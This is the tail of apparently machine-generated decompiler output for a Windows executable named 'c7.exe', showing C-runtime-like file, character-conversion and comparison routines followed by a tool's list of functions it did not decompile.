                  if ((int)v51 + 1 != v48) {
                    v53 = *(int *)v3;
                    if ((unsigned __int8)(*(_BYTE *)(v53 + v5 + 4) & 0x48) == 0) {
                      v54 = -v48;
                      sub_40ab97(a1, v54, v54 >> 31, 1);
                      v39 = v49;
                    }
                    else {
                      v55 = v49 + 1;
                      *(_BYTE *)(v53 + v5 + 5) = v50;
                      if (v48 >= 2) {
                        *(_BYTE *)(v5 + *(int *)v3 + 37) = *(_BYTE *)v55;
                        v55 = v49 + 2;
                      }
                      if (v48 == 3) {
                        *(_BYTE *)(v5 + *(int *)v3 + 38) = *(_BYTE *)v55;
                        v55++;
                      }
                      v39 = v55 - v48;
                    }
                  }
                }
                v56 = var_1C_1[2];
                v57 = (int)v39 - v56;
                length = MultiByteToWideChar(65001, 0, v56, v57, a2, a3 >> 1);
                var_1C_1[3] = length;
                if (length != 0) {
                  v59 = *(int *)v3;
                  var_1C_1[3] = length * 2;
                  *(int *)(v5 + v59 + 48) = (unsigned int)(length != v57);
                  goto LABEL_40d327;
                }
                error_code3 = GetLastError();
                goto LABEL_40d31c;
              }
            }
            error_code3 = GetLastError();
            if (error_code3 == 5) {
              v61 = sub_402f63();
              *(int *)v61 = 9;
              v62 = sub_402f76();
              *(int *)v62 = 5;
              goto LABEL_40d323;
            }
            if (error_code3 == 109) {
              var_1C_1[1] = 0;
              goto LABEL_40d327;
            }
LABEL_40d31c:
            sub_402f89(error_code3);
LABEL_40d323:
            var_1C_1[1] = -1;
LABEL_40d327:
            v63 = var_1C_1[2];
            if (v63 != a2) {
              sub_403258(v63);
            }
            v7 = var_1C_1[1];
            if (v7 != -2) {
              return v7;
            }
            v7 = var_1C_1[3];
            return v7;
          }
        }
LABEL_40d008:
        v64 = sub_402f76();
        *(int *)v64 = 0;
        v65 = sub_402f63();
        *(int *)v65 = 22;
      }
      else {
        v66 = sub_402f76();
        *(int *)v66 = 0;
        v67 = sub_402f63();
        *(int *)v67 = 9;
      }
      sub_403248();
LABEL_40d057:
      ;
    }
    v7 = -1;
    return v7;
  }
  v68 = sub_402f76();
  *(int *)v68 = 0;
  v69 = sub_402f63();
  *(int *)v69 = 9;
  return -1;
}


int __cdecl sub_40d4d2(int a1, int a2, int a3)
{
  int v1;
  int file_position;
  int error_code;
  int v4;
  int v5;

  v1 = sub_40b002(a1);
  if (v1 != -1) {
    // never ran
    file_position = SetFilePointer(v1, a2, 0, a3);
    if (file_position != -1) {
      error_code = 0;
    }
    else {
      error_code = GetLastError();
    }
    if (error_code == 0) {
      v4 = *(int *)((a1 >> 5) * 4 + (int)&dword_51a200) + ((a1 & 0x1f) << 6) + 4;
      *(_BYTE *)v4 &= 253;
    }
    else {
      sub_402f89(error_code);
      file_position = -1;
    }
    return file_position;
  }
  v5 = sub_402f63();
  *(int *)v5 = 9;
  return -1;
}


int __cdecl sub_40d547(int a1, int a2)
{
  int v1;
  int v2;
  int v3;
  char v4;
  char v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  unsigned __int8 v11;
  int v12;
  unsigned int v13;

  v1 = (a1 >> 5) * 4 + (int)&dword_51a200;
  v2 = (a1 & 0x1f) << 6;
  v3 = *(int *)v1 + v2;
  v4 = *(char *)(v3 + 36);
  v5 = *(char *)(v3 + 4);
  if (a2 == 16384) {
    // never ran
    v6 = v3 + 4;
    *(_BYTE *)v6 |= 128;
    v7 = *(int *)v1 + v2 + 36;
    *(_BYTE *)v7 &= 128;
  }
  else {
    // never ran
    if (a2 == 32768) {
      v8 = v3 + 4;
      *(_BYTE *)v8 &= 127;
    }
    else {
      if (a2 == 65536 || a2 == 131072) {
        v9 = v3 + 4;
        *(_BYTE *)v9 |= 128;
        v10 = *(int *)v1 + v2 + 36;
        v11 = (unsigned __int8)(*(_BYTE *)v10 & 0x82 | 2);
      }
      else {
        if (a2 != 262144) {
          goto LABEL_40d5e4;
        }
        v12 = v3 + 4;
        *(_BYTE *)v12 |= 128;
        v10 = *(int *)v1 + v2 + 36;
        v11 = (unsigned __int8)(*(_BYTE *)v10 & 0x81 | 1);
      }
      *(_BYTE *)v10 = v11;
    }
  }
LABEL_40d5e4:
  if (v5 >= 0) {
    // never ran
    return 32768;
  }
  v13 = -(unsigned int)((unsigned __int8)((char)(v4 * 2) >> 1) != 0);
  return (v13 & 0xc000) + 16384;
}


int __cdecl sub_40d602(int a1)
{
  int v1;

  if (a1 != 0) {
    // never ran
    *(int *)a1 = dword_51a1e8;
    return 0;
  }
  v1 = sub_402f63();
  *(int *)v1 = 22;
  sub_403248();
  return 22;
}


int __cdecl sub_40d711(int a1, int a2, unsigned int a3)
{
  int v1;

  if (dword_51a1e4 != 0) {
    // never ran
    return sub_40d62f(a1, a2, a3, 0);
  }
  if (a1 != 0 && (a2 != 0 && a3 < 0x80000000U)) {
    // never ran
    return sub_40dab0(a1, a2, a3);
  }
  v1 = sub_402f63();
  *(int *)v1 = 22;
  sub_403248();
  return 0x7fffffff;
}


int __cdecl sub_40d764(int a1, int a2, unsigned int a3)
{
  unsigned int v1;
  unsigned int v2;
  unsigned __int8 v3;
  unsigned __int8 v4;
  unsigned __int8 v5;
  int v6;
  unsigned __int8 v7;
  unsigned __int8 v8;
  unsigned __int8 v9;
  unsigned __int8 v10;

  if (a3 == 0) {
    // never ran
    return 0;
  }
  if (a3 >= 4) {
    // never ran
    v1 = a3 - 4;
    if (v1 != 0) {
      for (v2 = 0; v2 < v1; v2 += 4) {
        v3 = *(_BYTE *)a1;
        if (v3 == 0 || v3 != *(_BYTE *)a2) {
          v4 = *(_BYTE *)a1;
          v5 = *(_BYTE *)a2;
          v6 = (unsigned int)v4 - (unsigned int)v5;
          return v6;
        }
        v7 = *(_BYTE *)(a1 + 1);
        if (v7 == 0 || v7 != *(_BYTE *)(a2 + 1)) {
          v4 = *(_BYTE *)(a1 + 1);
          v5 = *(_BYTE *)(a2 + 1);
          v6 = (unsigned int)v4 - (unsigned int)v5;
          return v6;
        }
        v8 = *(_BYTE *)(a1 + 2);
        if (v8 == 0 || v8 != *(_BYTE *)(a2 + 2)) {
          v4 = *(_BYTE *)(a1 + 2);
          v5 = *(_BYTE *)(a2 + 2);
          v6 = (unsigned int)v4 - (unsigned int)v5;
          return v6;
        }
        v9 = *(_BYTE *)(a1 + 3);
        if (v9 == 0 || v9 != *(_BYTE *)(a2 + 3)) {
          v4 = *(_BYTE *)(a1 + 3);
          v5 = *(_BYTE *)(a2 + 3);
          v6 = (unsigned int)v4 - (unsigned int)v5;
          return v6;
        }
        a1 += 4;
        a2 += 4;
      }
      goto LABEL_40d7fe;
    }
  }
  v2 = 0;
LABEL_40d7fe:
  while (v2 < a3) {
    // never ran
    v10 = *(_BYTE *)a1;
    if (v10 == 0 || v10 != *(_BYTE *)a2) {
      v4 = *(_BYTE *)a1;
      v5 = *(_BYTE *)a2;
      v6 = (unsigned int)v4 - (unsigned int)v5;
      return v6;
    }
    v2++;
    a1++;
    a2++;
  }
  v6 = 0;
  return v6;
}


int __cdecl sub_40d824(void)
{
  int file_handle;

  file_handle = CreateFileW(&byte_40fa90, 0x40000000, 3, 0, 3, 0, 0);
  dword_413038 = file_handle;
  return file_handle;
}


int __cdecl sub_40d8de(int a1, unsigned int a2, int a3)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  typedef struct {
    unsigned __int8 f_0;
    unsigned __int8 unknown_1[3];
  } LocalFrame2;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  unsigned __int16 v7;
  int v8;
  LocalFrame frame;
  LocalFrame2 frame2;
  unsigned __int16 var_8;

  sub_403bbb(&frame, 0, a3);
  if ((unsigned int)a1 + 1 > 256) {
    // never ran
    v1 = a1 >> 8;
    v2 = sub_409dd0((unsigned __int8)v1,&frame);
    if (v2 == 0) {
      *(_WORD *)&frame2 = (unsigned __int8)a1;
      v3 = 1;
    }
    else {
      frame2.f_0 = (unsigned __int8)v1;
      *(_WORD *)((int)&frame2 + 1) = (unsigned __int8)a1;
      v3 = 2;
    }
    v4 = frame.f_0;
    v5 = sub_40c5f1(&frame, 1,&frame2, v3,&var_8,*(int *)(v4 + 4),*(int *)(v4 + 20), 1);
    if (v5 == 0) {
      if (frame.f_c != 0) {
        v6 = frame.f_8 + 112;
        *(int *)v6 &= 0xfffffffdU;
      }
      return 0;
    }
    v7 = var_8;
  }
  else {
    // never ran
    v7 = *(_WORD *)(*(int *)(frame.f_0 + 200) + a1 * 2);
  }
  if (frame.f_c == 0) {
    // never ran
    return v7 & a2;
  }
  v8 = frame.f_8 + 112;
  *(int *)v8 &= 0xfffffffdU;
  return v7 & a2;
}


int __cdecl sub_40d996(int a1, int a2)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  typedef struct {
    unsigned __int8 f_0;
    unsigned __int8 unknown_1[3];
  } LocalFrame2;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  LocalFrame frame;
  unsigned __int8 var_C_3 [4];
  LocalFrame2 frame2;

  sub_403bbb(&frame, 0, a2);
  if ((unsigned int)a1 > 255) {
    // never ran
    if (*(int *)(frame.f_0 + 172) >= 2) {
      v1 = a1 >> 8;
      v2 = sub_409dd0((unsigned __int8)v1,&frame);
      if (v2 != 0) {
        frame2.f_0 = (unsigned __int8)v1;
        *(_WORD *)((int)&frame2 + 1) = (unsigned __int8)a1;
        v3 = 2;
        goto LABEL_40da5d;
      }
    }
    v4 = sub_402f63();
    *(int *)v4 = 42;
    *(_WORD *)&frame2 = (unsigned __int8)a1;
    v3 = 1;
LABEL_40da5d:
    v5 = frame.f_0;
    v6 = sub_40c4c4(&frame,*(int *)(v5 + 20), 256,&frame2, v3, var_C_3, 3,*(int *)(v5 + 4), 1);
    if (v6 != 0) {
      v7 = var_C_3[0];
      if (v6 == 1) {
        goto LABEL_40da9a;
      }
      v7 = v7 << 8 | (unsigned int)var_C_3[1];
      goto LABEL_40da9a;
    }
  }
  else {
    // never ran
    v8 = frame.f_0;
    if (*(int *)(v8 + 172) < 2) {
      v9 = (unsigned __int16)(*(_WORD *)(*(int *)(v8 + 200) + a1 * 2) & 1);
    }
    else {
      v9 = sub_40d8de(a1, 1,&frame);
      v8 = frame.f_0;
    }
    if (v9 != 0) {
      v7 = *(_BYTE *)(*(int *)(v8 + 204) + a1);
      goto LABEL_40da9a;
    }
  }
  if (frame.f_c != 0) {
    // never ran
    v10 = frame.f_8 + 112;
    *(int *)v10 &= 0xfffffffdU;
  }
  return a1;
LABEL_40da9a:
  if (frame.f_c == 0) {
    // never ran
    return v7;
  }
  v11 = frame.f_8 + 112;
  *(int *)v11 &= 0xfffffffdU;
  return v7;
}

// machine code of c7.exe: 250 written of 277
//   not written: sub_1130: asm_sidt
//   not written: sub_14f0: it receives a value in a register no convention of C uses, and nothing in the program calls it
//   not written: sub_1af0: some of its ways are not known
//   not written: sub_28fa: a function that opens the stack and does not come back after its call
//   not written: sub_2ab6: an address of the stack that was not seen as such: -4
//   not written: sub_4f69: it jumps to an address that is computed
//   not written: sub_5e01: a function that opens the stack and does not come back after its call
//   not written: sub_976d: a function that opens the stack and does not come back after its call
//   not written: sub_9925: a call through an address, with a stack whose size is computed
//   not written: sub_dbb0 (RtlUnwind): only jumps to the import RtlUnwind
//   not written: code at +0x121d to +0x1261: it ran, and no function that is listed here reaches it
//   not written: code at +0x127b to +0x1292: it ran, and no function that is listed here reaches it
//   not written: code at +0x1b13 to +0x1b47: it ran, and no function that is listed here reaches it
//   not written: code at +0x28bc to +0x28d0: it ran, and no function that is listed here reaches it
//   not written: code at +0x393c to +0x3950: it ran, and no function that is listed here reaches it
//   not written: code at +0x3956 to +0x396e: it ran, and no function that is listed here reaches it
//   not written: code at +0x398c to +0x39da: it ran, and no function that is listed here reaches it
//   not written: code at +0x39dc to +0x39ed: it ran, and no function that is listed here reaches it
//   not written: code at +0x4900 to +0x492c: it ran, and no function that is listed here reaches it
//   not written: code at +0x4939 to +0x49af: it ran, and no function that is listed here reaches it
//   not written: code at +0x49bc to +0x49d6: it ran, and no function that is listed here reaches it
//   not written: code at +0x49df to +0x49ea: it ran, and no function that is listed here reaches it
//   not written: code at +0x4a13 to +0x4a26: it ran, and no function that is listed here reaches it
//   not written: code at +0x4a38 to +0x4a45: it ran, and no function that is listed here reaches it
//   not written: code at +0x4a52 to +0x4a6f: it ran, and no function that is listed here reaches it
//   not written: code at +0x6f33 to +0x6f45: it ran, and no function that is listed here reaches it
//   not written: code at +0x6f6f to +0x6f75: it ran, and no function that is listed here reaches it
// code in memory of no module (allocated, unpacked or generated while it ran): 0 written of 1
//   not written: region 0x73970000, 1 blocks ran: not part of this answer (ProtoPseudo <recording> --module memory:0x73970000)
// other modules where code ran: 0 written of 20
//   not written: 20 modules of Windows: they are not the program: not read
